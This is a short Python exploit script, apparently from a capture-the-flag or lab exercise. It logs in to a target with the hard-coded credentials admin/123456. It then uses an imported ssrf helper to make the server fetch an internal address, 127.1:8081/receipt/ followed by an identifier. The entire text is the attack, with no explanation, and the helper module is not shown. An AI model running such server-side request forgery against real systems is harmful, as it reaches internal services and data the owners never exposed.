from h import login, ssrf
s=login("admin","123456")
print(ssrf(s,"http://127.1:8081/receipt/a3642df2-a544-4410-ba03-3aa60b48caf3"))
